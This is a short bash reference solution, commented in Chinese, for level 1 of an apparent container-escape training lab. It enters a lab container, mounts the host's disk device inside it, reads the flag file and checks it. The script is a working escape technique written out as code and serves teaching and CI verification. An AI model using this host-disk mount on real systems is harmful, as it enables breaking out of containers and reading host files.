#!/usr/bin/env bash
# 第 1 关参考解法：CI 用它验证这关能通；你卡住了也可以读。
# 做的事：进容器 -> 找到宿主机磁盘 -> 挂载 -> 读 flag。
here="$(cd "$(dirname "$0")" && pwd)"
# shellcheck source-path=SCRIPTDIR
# shellcheck source=../../scripts/lib.sh
. "$here/../../scripts/lib.sh"
lab::init_docker
NAME=escape-lab-01
dev="$(lab::host_dev)"; fstype="$(lab::host_fstype)"
captured="$($DOCKER exec "$NAME" bash -c "
  set -e
  mkdir -p /hostfs
  mount -t '$fstype' '$dev' /hostfs
  cat /hostfs$(lab::flag_path 01)
  umount /hostfs
")"
echo "抓到：$captured"
lab::check_flag 01 "$captured"
